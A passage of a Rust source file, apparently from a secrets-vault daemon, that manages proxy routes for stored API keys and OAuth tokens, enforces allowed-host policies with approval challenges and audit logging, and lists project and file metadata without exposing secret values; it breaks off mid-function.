pub mod autonomy;
pub mod ca;
pub mod forward;
pub mod ipc;
pub mod remote_unlock;
pub mod share;

pub use autonomy::{
    GenerateSecretReq, OnboardWorkspaceReq, SecretGenSpec, UpdateMetadataReq,
};
pub use ca::{default_ca_dir, LocalCa};
pub use forward::{serve_proxy_with_connect, serve_proxy_with_connect_shutdown};
pub use ipc::{default_ipc_sock_path, handle_shared_ipc_request};
#[cfg(unix)]
pub use ipc::serve_local_ipc_with_shutdown;
pub use remote_unlock::{
    serve_lan_discovery_with_shutdown, ApproveUnlockChallengeReq, CreateUnlockChallengeReq,
    PendingUnlockChallenge, UnlockChallengeStatus, LAN_DISCOVERY_MAGIC, LAN_DISCOVERY_PORT,
};
pub use share::{
    build_share_drop_links, format_relay_share_error, parse_share_link_or_snippet,
    ParsedShareLink, ShareAcceptReq, ShareCreateLinkReq, ShareSendDirectReq, DEFAULT_RELAY_URL,
};

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use axum::body::{Body, Bytes};
use axum::extract::{Path, Query, State};
use axum::http::{HeaderMap, HeaderValue, Method, StatusCode, Uri};
use axum::response::{IntoResponse, Response};
use axum::routing::{any, get, post};
use axum::{Json, Router};
use base64::engine::general_purpose::STANDARD;
use base64::Engine;
use rand::Rng;
use serde::Deserialize;
use tokio::sync::{oneshot, Mutex, RwLock};
use url_parse_helper::extract_host;
use uuid::Uuid;
use veyl_policy::{
    ActiveGrant, ApprovalChallenge, ApprovalDecision, ApprovalDecisionPayload, ApprovalVerifier,
    DenyReason, PolicyDecision, PolicyEngine, SignedApprovalResponse, StreamingRedactor,
};
use veyl_store::{InjectMode, ItemPayload, ItemSummary, PolicyRule, VaultStore, MAX_FILE_BYTES, MAX_TOTAL_FILE_BYTES};

mod url_parse_helper {
    pub fn extract_host(base_url: &str) -> String {
        let rest = base_url
            .split("://")
            .nth(1)
            .unwrap_or(base_url);
        let host_port = rest.split('/').next().unwrap_or(rest);
        host_port.split(':').next().unwrap_or(host_port).to_ascii_lowercase()
    }
}

#[derive(Debug, Clone)]
pub struct ProxyRouteEntry {
    pub route_alias: String,
    pub item_id: String,
    pub title: String,
    pub project: Option<String>,
    pub env: String,
    pub inject_mode: InjectMode,
    pub header_name: Option<String>,
    pub header_prefix: Option<String>,
    pub allowed_hosts: Vec<String>,
    pub rules: Vec<PolicyRule>,
    pub upstream_base_url: String,
    pub secret_value: String,
    pub env_var: Option<String>,
    pub risk_tier: Option<String>,
    pub is_oauth: bool,
    pub client_id: Option<String>,
    pub token_url: Option<String>,
    pub refresh_token: Option<String>,
    pub expires_at: Option<i64>,
}

#[derive(Debug, Clone)]
pub struct PlaceholderLease {
    pub lease_id: String,
    pub placeholder: String,
    pub route_alias: String,
    pub item_id: String,
    pub expires_at: i64,
}

struct PendingApproval {
    challenge: ApprovalChallenge,
    tx: Option<oneshot::Sender<Result<ApprovalDecisionPayload, String>>>,
}

#[derive(Debug, Clone)]
pub struct AuthorizeError {
    pub status: StatusCode,
    pub message: String,
}

pub struct ProxyState {
    pub store: Option<Arc<Mutex<VaultStore>>>,
    source: std::sync::RwLock<String>,
    db_path: RwLock<Option<PathBuf>>,
    last_db_mtimes: Mutex<Option<(Option<SystemTime>, Option<SystemTime>)>>,
    pub routes: RwLock<HashMap<String, ProxyRouteEntry>>,
    pub placeholders: RwLock<HashMap<String, PlaceholderLease>>,
    pub grants: RwLock<Vec<ActiveGrant>>,
    pending_approvals: RwLock<HashMap<String, PendingApproval>>,
    pub(crate) pending_unlocks: RwLock<HashMap<String, PendingUnlockChallenge>>,
    verifier: Mutex<ApprovalVerifier>,
    pub trusted_device_pks: RwLock<HashMap<String, [u8; 32]>>,
    pub allow_local_dev_approval: bool,
    pub approval_timeout_sec: u64,
    pub http_client: reqwest::Client,
    pub local_ca: RwLock<Option<Arc<LocalCa>>>,
    pub total_requests: AtomicU64,
    pub blocked_exfils: AtomicU64,
    pub connect_intercepted: AtomicU64,
    pub passthrough_tunnels: AtomicU64,
    pub reload_seq: AtomicU64,
    pub audit_events: RwLock<Vec<String>>,
}

impl ProxyState {
    pub fn new(store: Option<Arc<Mutex<VaultStore>>>, allow_local_dev_approval: bool) -> Arc<Self> {
        let client = reqwest::Client::builder()
            .no_proxy()
            .timeout(Duration::from_secs(30))
            .build()
            .expect("reqwest client");
        Self::with_http_client(store, allow_local_dev_approval, client)
    }

    pub fn with_http_client(
        store: Option<Arc<Mutex<VaultStore>>>,
        allow_local_dev_approval: bool,
        http_client: reqwest::Client,
    ) -> Arc<Self> {
        Arc::new(Self {
            store,
            source: std::sync::RwLock::new("kuropassd".to_string()),
            db_path: RwLock::new(None),
            last_db_mtimes: Mutex::new(None),
            routes: RwLock::new(HashMap::new()),
            placeholders: RwLock::new(HashMap::new()),
            grants: RwLock::new(Vec::new()),
            pending_approvals: RwLock::new(HashMap::new()),
            pending_unlocks: RwLock::new(HashMap::new()),
            verifier: Mutex::new(ApprovalVerifier::new()),
            trusted_device_pks: RwLock::new(HashMap::new()),
            allow_local_dev_approval,
            approval_timeout_sec: 60,
            http_client,
            local_ca: RwLock::new(None),
            total_requests: AtomicU64::new(0),
            blocked_exfils: AtomicU64::new(0),
            connect_intercepted: AtomicU64::new(0),
            passthrough_tunnels: AtomicU64::new(0),
            reload_seq: AtomicU64::new(0),
            audit_events: RwLock::new(Vec::new()),
        })
    }

    pub async fn attach_local_ca(&self, ca: Arc<LocalCa>) {
        *self.local_ca.write().await = Some(ca);
    }

    pub async fn attach_db_path(&self, path: PathBuf) {
        *self.db_path.write().await = Some(path);
    }

    pub async fn is_vault_unlocked(&self) -> bool {
        match self.store {
            Some(ref store_arc) => store_arc.lock().await.is_unlocked(),
            None => true,
        }
    }

    pub async fn pending_approvals_count(&self) -> usize {
        self.pending_approvals.read().await.len()
    }

    pub async fn clear_runtime_state_on_lock(&self) {
        self.routes.write().await.clear();
        self.placeholders.write().await.clear();
        self.grants.write().await.clear();
        let mut pending = self.pending_approvals.write().await;
        for (_, mut entry) in pending.drain() {
            if let Some(tx) = entry.tx.take() {
                let _ = tx.send(Err("vault locked".into()));
            }
        }
        *self.last_db_mtimes.lock().await = None;
    }

    pub async fn allowed_hosts_snapshot(&self) -> Vec<String> {
        let routes = self.routes.read().await;
        let mut set = BTreeSet::new();
        for r in routes.values() {
            for h in &r.allowed_hosts {
                let norm = normalize_allowed_host(h);
                if !norm.is_empty() {
                    set.insert(norm);
                }
            }
        }
        set.into_iter().collect()
    }

    pub async fn should_intercept_host(&self, host: &str) -> bool {
        let target = normalize_allowed_host(host);
        if target.is_empty() {
            return false;
        }
        let routes = self.routes.read().await;
        routes.values().any(|r| {
            r.allowed_hosts
                .iter()
                .any(|h| normalize_allowed_host(h) == target)
        })
    }

    pub async fn register_route(&self, entry: ProxyRouteEntry) {
        self.routes
            .write()
            .await
            .insert(entry.route_alias.clone(), entry);
    }

    pub async fn mint_lease(&self, route_alias: &str, ttl_sec: u64) -> Option<PlaceholderLease> {
        let route = self.routes.read().await.get(route_alias).cloned()?;
        let placeholder = make_placeholder();
        let lease = PlaceholderLease {
            lease_id: format!("lease_{}", Uuid::now_v7()),
            placeholder: placeholder.clone(),
            route_alias: route_alias.to_string(),
            item_id: route.item_id,
            expires_at: now_unix() + ttl_sec as i64,
        };
        self.placeholders
            .write()
            .await
            .insert(placeholder, lease.clone());
        Some(lease)
    }

    pub async fn mint_lease_by_item_id(
        &self,
        item_id: &str,
        ttl_sec: u64,
    ) -> Option<PlaceholderLease> {
        let alias = {
            let routes = self.routes.read().await;
            routes
                .values()
                .find(|r| r.item_id == item_id)
                .map(|r| r.route_alias.clone())
        };
        let alias = match alias {
            Some(a) => a,
            None => {
                self.sync_from_store().await;
                let routes = self.routes.read().await;
                routes
                    .values()
                    .find(|r| r.item_id == item_id)
                    .map(|r| r.route_alias.clone())?
            }
        };
        self.mint_lease(&alias, ttl_sec).await
    }

    pub async fn sync_from_store(&self) -> usize {
        let Some(ref store_arc) = self.store else {
            return self.routes.read().await.len();
        };
        let items = {
            let mut guard = store_arc.lock().await;
            if !guard.is_unlocked() {
                drop(guard);
                self.routes.write().await.clear();
                *self.last_db_mtimes.lock().await = None;
                return 0;
            }
            let _ = guard.reload_in_memory_index();
            match guard.all_unlocked_items() {
                Ok(it) => it,
                Err(_) => return 0,
            }
        };
        let mut map = self.routes.write().await;
        map.clear();
        for (item_id, _vault_id, _vt, payload) in items {
            match payload {
                ItemPayload::ApiSecret(sec) => {
                    if let Some(first_host) = sec.allowed_hosts.first() {
                        let alias = unique_route_alias(&map, &sec.title, &sec.env, &item_id);
                        let upstream_base_url = build_upstream_base_url(first_host);
                        let risk_tier = Some(format!("{:?}", sec.risk_tier).to_ascii_lowercase());
                        map.insert(
                            alias.clone(),
                            ProxyRouteEntry {
                                route_alias: alias,
                                item_id,
                                title: sec.title,
                                project: sec.project.clone(),
                                env: sec.env,
                                inject_mode: sec.inject_mode,
                                header_name: sec.header_name,
                                header_prefix: sec.header_prefix,
                                allowed_hosts: sec.allowed_hosts.clone(),
                                rules: sec.rules,
                                upstream_base_url,
                                secret_value: sec.value,
                                env_var: Some(sec.env_var),
                                risk_tier,
                                is_oauth: false,
                                client_id: None,
                                token_url: None,
                                refresh_token: None,
                                expires_at: sec.expires_at,
                            },
                        );
                    }
                }
                ItemPayload::OauthCredential(oauth) => {
                    if let Some(first_host) = oauth.allowed_hosts.first() {
                        let alias = unique_route_alias(&map, &oauth.title, "oauth", &item_id);
                        let upstream_base_url = build_upstream_base_url(first_host);
                        let env_var = Some(format!(
                            "{}_ACCESS_TOKEN",
                            oauth.provider.to_ascii_uppercase()
                        ));
                        let risk_tier = Some(format!("{:?}", oauth.risk_tier).to_ascii_lowercase());
                        map.insert(
                            alias.clone(),
                            ProxyRouteEntry {
                                route_alias: alias,
                                item_id,
                                title: oauth.title,
                                project: oauth.project.clone(),
                                env: "oauth".into(),
                                inject_mode: InjectMode::Header,
                                header_name: Some("Authorization".into()),
                                header_prefix: Some("Bearer ".into()),
                                allowed_hosts: oauth.allowed_hosts.clone(),
                                rules: oauth.rules,
                                upstream_base_url,
                                secret_value: oauth.access_token,
                                env_var,
                                risk_tier,
                                is_oauth: true,
                                client_id: Some(oauth.client_id),
                                token_url: Some(oauth.token_url),
                                refresh_token: oauth.refresh_token,
                                expires_at: Some(oauth.expires_at),
                            },
                        );
                    }
                }
                _ => {}
            }
        }
        let len = map.len();
        drop(map);
        if let Some(p) = self.db_path.read().await.clone() {
            *self.last_db_mtimes.lock().await = Some(snapshot_db_mtimes(&p));
        }
        len
    }

    pub async fn sync_from_store_if_changed(&self) -> usize {
        if self.store.is_none() {
            return self.routes.read().await.len();
        }
        if !self.is_vault_unlocked().await {
            self.clear_runtime_state_on_lock().await;
            return 0;
        }
        if let Some(p) = self.db_path.read().await.clone() {
            let cur = snapshot_db_mtimes(&p);
            let prev = *self.last_db_mtimes.lock().await;
            if prev == Some(cur) {
                return self.routes.read().await.len();
            }
        }
        self.sync_from_store().await
    }

    pub async fn record_audit(
        &self,
        actor: &str,
        event_type: &str,
        item_id: Option<&str>,
        target_host: Option<&str>,
        method: Option<&str>,
        path: Option<&str>,
        status: Option<i64>,
        detail: &str,
    ) {
        self.audit_events
            .write()
            .await
            .push(format!("{event_type}:{}:{}", target_host.unwrap_or("-"), detail));
        if let Some(ref store_arc) = self.store {
            let guard = store_arc.lock().await;
            let _ = guard.append_audit(
                actor,
                event_type,
                item_id,
                target_host,
                method,
                path,
                status,
                &serde_json::json!({ "detail": detail }).to_string(),
            );
        }
    }

    #[allow(clippy::too_many_arguments)]
    pub async fn authorize_request_detailed(
        &self,
        entry: &ProxyRouteEntry,
        actor: &str,
        method: &str,
        target_host: &str,
        upstream_path: &str,
        body_json: Option<&serde_json::Value>,
        reason: Option<&str>,
    ) -> Result<(), AuthorizeError> {
        let decision = {
            let grants = self.grants.read().await;
            PolicyEngine::evaluate_request(
                &entry.item_id,
                &entry.allowed_hosts,
                &entry.rules,
                method,
                target_host,
                upstream_path,
                body_json,
                &grants,
                now_unix(),
            )
        };

        match decision {
            PolicyDecision::Deny {
                reason: deny_reason,
                detail,
            } => {
                let (ev_type, msg) = if deny_reason == DenyReason::ExfiltrationHostMismatch {
                    self.blocked_exfils.fetch_add(1, Ordering::Relaxed);
                    (
                        "exfil_blocked",
                        format!("Veyl Exfiltration Blocked: {detail}"),
                    )
                } else {
                    ("policy_deny", detail)
                };
                self.record_audit(
                    actor,
                    ev_type,
                    Some(&entry.item_id),
                    Some(target_host),
                    Some(method),
                    Some(upstream_path),
                    Some(403),
                    &msg,
                )
                .await;
                Err(AuthorizeError {
                    status: StatusCode::FORBIDDEN,
                    message: msg,
                })
            }
            PolicyDecision::AllowByGrant { grant_id } => {
                let mut grants = self.grants.write().await;
                if let Some(g) = grants.iter_mut().find(|g| g.grant_id == grant_id) {
                    g.used_count += 1;
                }
                Ok(())
            }
            PolicyDecision::RequireApproval { max_ttl_sec } => {
                let challenge_id = format!("ch_{}", Uuid::now_v7());
                let (tx, rx) = oneshot::channel();
                let reason_text = reason
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .map(ToString::to_string)
                    .unwrap_or_else(|| format!("{method} {upstream_path}"));
                let challenge = ApprovalChallenge {
                    challenge_id: challenge_id.clone(),
                    nonce: make_placeholder(),
                    requester_process: actor.to_string(),
                    item_id: entry.item_id.clone(),
                    item_title: entry.title.clone(),
                    target_host: target_host.to_string(),
                    http_method: method.to_string(),
                    http_path: upstream_path.to_string(),
                    reason: reason_text,
                    suggested_ttl_sec: max_ttl_sec.min(300),
                    expires_at: now_unix() + self.approval_timeout_sec as i64,
                };
                self.pending_approvals.write().await.insert(
                    challenge_id.clone(),
                    PendingApproval {
                        challenge,
                        tx: Some(tx),
                    },
                );

                let wait_res = tokio::time::timeout(
                    Duration::from_secs(self.approval_timeout_sec),
                    rx,
                )
                .await;

                match wait_res {
                    Ok(Ok(Ok(_approved))) => Ok(()),
                    _ => {
                        self.pending_approvals.write().await.remove(&challenge_id);
                        self.record_audit(
                            actor,
                            "approval_denied",
                            Some(&entry.item_id),
                            Some(target_host),
                            Some(method),
                            Some(upstream_path),
                            Some(403),
                            "approval denied or timed out",
                        )
                        .await;
                        Err(AuthorizeError {
                            status: StatusCode::FORBIDDEN,
                            message: "approval denied or timed out".into(),
                        })
                    }
                }
            }
            PolicyDecision::Allow => Ok(()),
        }
    }

    pub async fn refresh_oauth_if_needed(&self, entry: &mut ProxyRouteEntry) -> Result<(), String> {
        if entry.is_oauth {
            if let Some(exp) = entry.expires_at {
                if exp <= now_unix() + 30 {
                    refresh_oauth_entry(self, entry).await?;
                }
            }
        }
        Ok(())
    }

    pub(crate) async fn evaluate_and_authorize_request(
        &self,
        entry: &ProxyRouteEntry,
        method: &str,
        target_host: &str,
        upstream_path: &str,
        body_json: Option<&serde_json::Value>,
    ) -> Result<(), Response> {
        self.authorize_request_detailed(
            entry,
            "veyl-proxy",
            method,
            target_host,
            upstream_path,
            body_json,
            None,
        )
        .await
        .map_err(|err| {
            (
                err.status,
                Json(serde_json::json!({ "error": err.message })),
            )
                .into_response()
        })
    }

    /// Sets the runtime source label reported by `/_veyl/health`.
    pub fn set_source_label(&self, label: impl Into<String>) {
        if let Ok(mut guard) = self.source.write() {
            *guard = label.into();
        }
    }

    /// Returns the runtime source label reported by `/_veyl/health`.
    pub fn source_label(&self) -> String {
        self.source
            .read()
            .map(|g| g.clone())
            .unwrap_or_else(|_| "kuropassd".to_string())
    }

    /// Clears cached plaintext routes, leases, grants, and fails pending approval requests.
    pub async fn clear_sensitive_state(&self) {
        self.routes.write().await.clear();
        self.placeholders.write().await.clear();
        self.grants.write().await.clear();
        let mut pending = self.pending_approvals.write().await;
        for (_, mut entry) in pending.drain() {
            if let Some(tx) = entry.tx.take() {
                let _ = tx.send(Err("vault locked".to_string()));
            }
        }
    }

    /// Returns whether an in-process unlocked `VaultStore` is attached.
    pub async fn is_store_unlocked(&self) -> bool {
        let Some(ref store_arc) = self.store else {
            return false;
        };
        store_arc.lock().await.is_unlocked()
    }


    /// Lists policy-protected route metadata without exposing any plaintext secrets.
    pub async fn list_routes_metadata(
        &self,
        env: Option<&str>,
        project: Option<&str>,
        query: Option<&str>,
    ) -> Vec<serde_json::Value> {
        let env_clean = env.map(str::trim).filter(|s| !s.is_empty());
        let project_clean = project.map(str::trim).filter(|s| !s.is_empty());
        let query_lower = query
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);

        let routes = self.routes.read().await;
        let mut out = Vec::new();
        for r in routes.values() {
            if let Some(ef) = env_clean {
                if !r.env.eq_ignore_ascii_case(ef) {
                    continue;
                }
            }
            if !matches_project_filter(r.project.as_deref(), project_clean) {
                continue;
            }
            if let Some(ref q) = query_lower {
                let proj_match = r
                    .project
                    .as_deref()
                    .map(|p| p.to_ascii_lowercase().contains(q))
                    .unwrap_or(false);
                if !r.route_alias.to_ascii_lowercase().contains(q)
                    && !r.title.to_ascii_lowercase().contains(q)
                    && !proj_match
                    && !r
                        .allowed_hosts
                        .iter()
                        .any(|h| h.to_ascii_lowercase().contains(q))
                {
                    continue;
                }
            }
            out.push(serde_json::json!({
                "handle": r.route_alias,
                "item_id": r.item_id,
                "title": r.title,
                "project": r.project,
                "env": r.env,
                "env_var": r.env_var,
                "risk_tier": r.risk_tier,
                "allowed_hosts": r.allowed_hosts,
                "is_oauth": r.is_oauth,
                "expires_at": r.expires_at,
            }));
        }
        out.sort_by(|a, b| a["handle"].as_str().cmp(&b["handle"].as_str()));
        out
    }

    /// Aggregates unlocked vault items (or route entries when no store is attached) by project.
    pub async fn list_projects_metadata(&self, query: Option<&str>) -> Vec<serde_json::Value> {
        let query_lower = query
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);

        #[derive(Default)]
        struct ProjAgg {
            is_unassigned: bool,
            item_count: usize,
            envs: BTreeSet<String>,
            kinds: BTreeMap<String, usize>,
        }

        let mut map: BTreeMap<String, ProjAgg> = BTreeMap::new();
        let mut used_store = false;

        if let Some(ref store_arc) = self.store {
            let mut guard = store_arc.lock().await;
            if guard.is_unlocked() {
                let _ = guard.reload_in_memory_index();
                if let Ok(items) = guard.all_unlocked_items() {
                    used_store = true;
                    for (_id, _vid, _vt, payload) in items {
                        let proj_opt = payload.effective_project();
                        let (key, unassigned) = match proj_opt {
                            Some(p) => (p, false),
                            None => ("未归类".to_string(), true),
                        };
                        let agg = map.entry(key).or_default();
                        agg.is_unassigned = unassigned;
                        agg.item_count += 1;
                        if let Some(e) = payload.env() {
                            agg.envs.insert(e.to_string());
                        }
                        *agg.kinds.entry(payload.kind_name().to_string()).or_insert(0) += 1;
                    }
                }
            }
        }

        if !used_store {
            let routes = self.routes.read().await;
            for r in routes.values() {
                let (key, unassigned) = match r.project.as_deref() {
                    Some(p) => (p.to_string(), false),
                    None => ("未归类".to_string(), true),
                };
                let agg = map.entry(key).or_default();
                agg.is_unassigned = unassigned;
                agg.item_count += 1;
                agg.envs.insert(r.env.clone());
                let k = if r.is_oauth {
                    "oauth_credential"
                } else {
                    "api_secret"
                };
                *agg.kinds.entry(k.to_string()).or_insert(0) += 1;
            }
        }

        let mut list: Vec<serde_json::Value> = map
            .into_iter()
            .filter(|(name, _)| match &query_lower {
                Some(q) => name.to_ascii_lowercase().contains(q),
                None => true,
            })
            .map(|(name, agg)| {
                serde_json::json!({
                    "project": name,
                    "is_unassigned": agg.is_unassigned,
                    "item_count": agg.item_count,
                    "envs": agg.envs.into_iter().collect::<Vec<_>>(),
                    "kinds": agg.kinds,
                })
            })
            .collect();
        list.sort_by(|a, b| {
            let ua = a["is_unassigned"].as_bool().unwrap_or(false);
            let ub = b["is_unassigned"].as_bool().unwrap_or(false);
            ua.cmp(&ub)
                .then_with(|| a["project"].as_str().cmp(&b["project"].as_str()))
        });
        list
    }

    /// Returns file storage quota and file/attachment metadata without reading plaintext file bytes.
    pub async fn list_files_metadata(
        &self,
        project: Option<&str>,
        query: Option<&str>,
    ) -> serde_json::Value {
        let project_clean = project.map(str::trim).filter(|s| !s.is_empty());
        let query_lower = query
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);

        let mut usage = serde_json::json!({
            "used_bytes": 0,
            "max_total_bytes": MAX_TOTAL_FILE_BYTES,
            "max_file_bytes": MAX_FILE_BYTES,
            "file_count": 0,
        });
        let mut files = Vec::new();

        if let Some(ref store_arc) = self.store {
            let mut guard = store_arc.lock().await;
            if guard.is_unlocked() {
                let _ = guard.reload_in_memory_index();
                if let Ok(u) = guard.storage_usage() {
                    if let Ok(v) = serde_json::to_value(u) {
                        usage = v;
                    }
                }
                if let Ok(items) = guard.all_unlocked_items() {
                    for (item_id, _vid, _vt, payload) in items {
                        let all_atts = payload.all_attachments();
                        if !matches!(payload, ItemPayload::SecureFile(_)) && all_atts.is_empty() {
                            continue;
                        }
                        let eff_proj = payload.effective_project();
                        if !matches_project_filter(eff_proj.as_deref(), project_clean) {
                            continue;
                        }
                        if let Some(ref q) = query_lower {
                            let title_hit = payload.title().to_ascii_lowercase().contains(q);
                            let proj_hit = eff_proj
                                .as_deref()
                                .map(|p| p.to_ascii_lowercase().contains(q))
                                .unwrap_or(false);
                            let att_hit = all_atts.iter().any(|a| {
                                a.file_name.to_ascii_lowercase().contains(q)
                                    || a.mime_type.to_ascii_lowercase().contains(q)
                            });
                            if !title_hit && !proj_hit && !att_hit {
                                continue;
                            }
                        }
                        let (file_name, file_size, mime_type) = match &payload {
                            ItemPayload::SecureFile(sf) => (
                                Some(sf.file.file_name.clone()),
                                Some(sf.file.size_bytes),
                                Some(sf.file.mime_type.clone()),
                            ),
                            _ => (None, None, None),
                        };
                        files.push(serde_json::json!({
                            "item_id": item_id,
                            "title": payload.title(),
                            "kind": payload.kind_name(),
                            "project": eff_proj,
                            "env": payload.env(),
                            "file_name": file_name,
                            "file_size": file_size,
                            "mime_type": mime_type,
                            "attachment_count": all_atts.len(),
                            "attachments": all_atts,
                        }));
                    }
                }
            }
        }
        files.sort_by(|a, b| a["title"].as_str().cmp(&b["title"].as_str()));
        serde_json::json!({
            "usage": usage,
            "files": files,
        })
    }

    /// Lists decrypted item metadata summaries without exposing plaintext passwords, API keys, or file bytes.
    pub async fn list_items_metadata(
        &self,
        query: Option<&str>,
        project: Option<&str>,
        kind: Option<&str>,
        env: Option<&str>,
    ) -> Vec<ItemSummary> {
        let Some(ref store_arc) = self.store else {
            return Vec::new();
        };
        let query_clean = query.map(str::trim).filter(|s| !s.is_empty());
        let project_clean = project.map(str::trim).filter(|s| !s.is_empty());
        let kind_clean = kind.map(str::trim).filter(|s| !s.is_empty());
        let env_clean = env.map(str::trim).filter(|s| !s.is_empty());

        let mut guard = store_arc.lock().await;
        if !guard.is_unlocked() {
            return Vec::new();
        }
        let _ = guard.reload_in_memory_index();
        let Ok(items) = guard.list_summaries(query_clean, env_clean) else {
            return Vec::new();
        };
        items
            .into_iter()
            .filter(|it| matches_project_filter(it.project.as_deref(), project_clean))
            .filter(|it| match kind_clean {
                Some(k) => it.kind.eq_ignore_ascii_case(k),
                None => true,
            })
            .collect()
    }

    /// Returns a zero-plaintext project overview for the given `cwd` and/or `project` + `env`.
    /// Discovers `.kuropass.toml`, Git repo binding, env variable keys, handles, logins, SSH keys,
    /// secure notes, and secure files without ever returning secret values.
    pub async fn project_context_metadata(
        &self,
        cwd: Option<&str>,
        project: Option<&str>,
        env: Option<&str>,
    ) -> serde_json::Value {
        self.sync_from_store_if_changed().await;
        let cwd_clean = cwd.map(str::trim).filter(|s| !s.is_empty());
        let explicit_project = project.map(str::trim).filter(|s| !s.is_empty());
        let explicit_env = env.map(str::trim).filter(|s| !s.is_empty());

        let manifest = cwd_clean
            .and_then(|d| veyl_store::discover_project_manifest(std::path::Path::new(d)).ok())
            .flatten();
        let detected_git = cwd_clean
            .and_then(|d| veyl_store::detect_git_workspace(std::path::Path::new(d)).ok())
            .flatten();

        let all_projects = self.list_projects_metadata(None).await;
        let available_projects: Vec<String> = all_projects
            .iter()
            .filter(|p| !p["is_unassigned"].as_bool().unwrap_or(false))
            .filter_map(|p| p["project"].as_str().map(ToString::to_string))
            .collect();

        let mut repo_trusted = false;
        let mut trusted_repo_id: Option<String> = None;
        let mut trusted_default_env: Option<String> = None;
        let mut unlocked = false;

        let mut all_items: Vec<(String, String, veyl_store::VaultType, ItemPayload)> = Vec::new();
        if let Some(ref store_arc) = self.store {
            let mut guard = store_arc.lock().await;
            unlocked = guard.is_unlocked();
            if unlocked {
                let _ = guard.reload_in_memory_index();
                if let Some(d) = cwd_clean {
                    if let Ok(tw) = guard.verify_trusted_workspace(std::path::Path::new(d)) {
                        repo_trusted = true;
                        trusted_repo_id = Some(tw.repo_id);
                        trusted_default_env = Some(tw.default_env);
                    }
                }
                if let Ok(items) = guard.all_unlocked_items() {
                    all_items = items;
                }
            }
        }

        let repo_id = trusted_repo_id
            .clone()
            .or_else(|| manifest.as_ref().and_then(|m| m.repo.clone()))
            .or_else(|| detected_git.as_ref().map(|g| g.repo_id.clone()));

        let repo_tail_match = repo_id
            .as_deref()
            .and_then(|r| r.rsplit('/').next())
            .and_then(|tail| {
                available_projects
                    .iter()
                    .find(|p| p.eq_ignore_ascii_case(tail))
                    .cloned()
            });

        let dir_name_match = cwd_clean
            .and_then(|d| std::path::Path::new(d).file_name())
            .and_then(|n| n.to_str())
            .and_then(|name| {
                available_projects
                    .iter()
                    .find(|p| p.eq_ignore_ascii_case(name))
                    .cloned()
            });

        let (resolved_project, resolution_source) = if let Some(p) = explicit_project {
            (Some(p.to_string()), "explicit_project")
        } else if let Some(ref m) = manifest {
            (
                Some(m.project.clone()),
                if repo_trusted {
                    "manifest+trusted_repo"
                } else {
                    "manifest"
                },
            )
        } else if repo_trusted {
            (
                repo_tail_match.clone().or_else(|| {
                    repo_id
                        .as_deref()
                        .and_then(|r| r.rsplit('/').next())
                        .map(ToString::to_string)
                }),
                "trusted_repo",
            )
        } else if let Some(m) = repo_tail_match {
            (Some(m), "git_repo_hint")
        } else if let Some(m) = dir_name_match {
            (Some(m), "dir_name_hint")
        } else {
            (None, "unbound")
        };

        let effective_env = explicit_env
            .map(ToString::to_string)
            .or_else(|| manifest.as_ref().map(|m| m.default_env.clone()))
            .or(trusted_default_env)
            .unwrap_or_else(|| "dev".to_string());

        let routes_by_item: HashMap<String, (String, Vec<String>)> = {
            let routes = self.routes.read().await;
            routes
                .values()
                .map(|r| {
                    (
                        r.item_id.clone(),
                        (r.route_alias.clone(), r.allowed_hosts.clone()),
                    )
                })
                .collect()
        };

        let mut env_keys = Vec::new();
        let mut present_env_names: BTreeSet<String> = BTreeSet::new();
        let mut logins = Vec::new();
        let mut ssh_keys = Vec::new();
        let mut notes = Vec::new();
        let mut files = Vec::new();

        for (item_id, _vid, _vt, payload) in &all_items {
            let eff_proj = payload.effective_project();
            let proj_hit = match resolved_project.as_deref() {
                Some(target) => eff_proj
                    .as_deref()
                    .map(|p| p.eq_ignore_ascii_case(target))
                    .unwrap_or(false),
                None => false,
            };
            let repo_hit = match repo_id.as_deref() {
                Some(rid) => payload
                    .git_repos()
                    .iter()
                    .any(|g| g.repo_id.eq_ignore_ascii_case(rid)),
                None => false,
            };
            if !proj_hit && !repo_hit {
                continue;
            }

            match payload {
                ItemPayload::ApiSecret(sec) => {
                    if sec.env.eq_ignore_ascii_case(&effective_env) || sec.env == "*" {
                        present_env_names.insert(sec.env_var.clone());
                    }
                    let route = routes_by_item.get(item_id);
                    env_keys.push(serde_json::json!({
                        "key": sec.env_var,
                        "is_secret": true,
                        "env": sec.env,
                        "source_kind": "api_secret",
                        "item_id": item_id,
                        "title": sec.title,
                        "has_proxy_route": route.is_some(),
                        "route_handle": route.map(|(h, _)| h.as_str()),
                        "allowed_hosts": sec.allowed_hosts,
                    }));
                }
                ItemPayload::OauthCredential(oauth) => {
                    let key_name = format!(
                        "{}_ACCESS_TOKEN",
                        oauth.provider.trim().to_ascii_uppercase()
                    );
                    present_env_names.insert(key_name.clone());
                    let route = routes_by_item.get(item_id);
                    env_keys.push(serde_json::json!({
                        "key": key_name,
                        "is_secret": true,
                        "env": "oauth",
                        "source_kind": "oauth_credential",
                        "item_id": item_id,
                        "title": oauth.title,
                        "has_proxy_route": route.is_some(),
                        "route_handle": route.map(|(h, _)| h.as_str()),
                        "allowed_hosts": oauth.allowed_hosts,
                    }));
                }
                ItemPayload::EnvBundle(bundle) => {
                    let env_match =
                        bundle.env.eq_ignore_ascii_case(&effective_env) || bundle.env == "*";
                    for entry in &bundle.entries {
                        if env_match {
                            present_env_names.insert(entry.key.clone());
                        }
                        env_keys.push(serde_json::json!({
                            "key": entry.key,
                            "is_secret": entry.secret,
                            "env": bundle.env,
                            "source_kind": "env_bundle",
                            "item_id": item_id,
                            "title": bundle.title,
                            "has_proxy_route": false,
                            "route_handle": serde_json::Value::Null,
                            "allowed_hosts": [],
                        }));
                    }
                }
                ItemPayload::Login(login) => {
                    let urls: Vec<&str> = login.uris.iter().map(|u| u.uri.as_str()).collect();
                    logins.push(serde_json::json!({
                        "item_id": item_id,
                        "title": login.title,
                        "username": login.username,
                        "urls": urls,
                        "has_totp": login.totp.is_some(),
                        "tags": login.tags,
                    }));
                }
                ItemPayload::SshKey(ssh) => {
                    let hosts: Vec<serde_json::Value> = ssh
                        .hosts
                        .iter()
                        .map(|h| {
                            serde_json::json!({
                                "alias": h.alias,
                                "hostname": h.hostname,
                                "user": h.user,
                                "port": h.port,
